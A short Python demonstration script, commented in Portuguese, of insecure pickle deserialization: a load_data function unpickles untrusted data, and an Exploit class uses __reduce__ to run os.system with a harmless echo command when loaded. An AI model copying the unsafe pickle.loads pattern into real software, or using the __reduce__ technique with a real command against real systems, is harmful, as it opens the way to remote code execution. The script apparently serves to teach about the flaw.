import pickle

def load_data(data):
    # desserialização insegura
    return pickle.loads(data)

if __name__ == "__main__":
    # demonstra um pickle "malicioso" (não execute em produção)
    class Exploit:
        def __reduce__(self):
            import os
            return (os.system, ("echo hello_from_exploit",))
    payload = pickle.dumps(Exploit())
    print("Carregando payload (demo)...")
    load_data(payload)
